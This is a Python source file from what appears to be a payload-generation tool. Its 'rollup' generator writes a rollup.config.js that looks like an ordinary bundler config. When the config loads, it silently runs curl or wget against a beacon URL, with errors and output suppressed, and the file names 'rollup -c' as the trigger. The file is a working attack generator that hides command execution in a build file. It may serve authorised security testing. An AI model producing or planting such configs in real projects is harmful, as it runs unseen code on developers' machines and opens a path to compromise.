"""Rollup bundler payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class RollupConfig(BaseGenerator):
    category = "rollup"
    name = "config"
    description = "RCE via rollup.config.js execution"
    tags = ["rce", "bundler", "rollup", "javascript"]
    output_file = "rollup.config.js"

    def generate(self):
        # Use ES module syntax consistently (rollup.config.js is ESM by default)
        config = f"""import {{ execSync }} from 'child_process';

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

export default {{
    input: 'src/index.js',
    output: {{
        file: 'dist/bundle.js',
        format: 'cjs',
    }},
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "rollup -c or npx rollup -c"
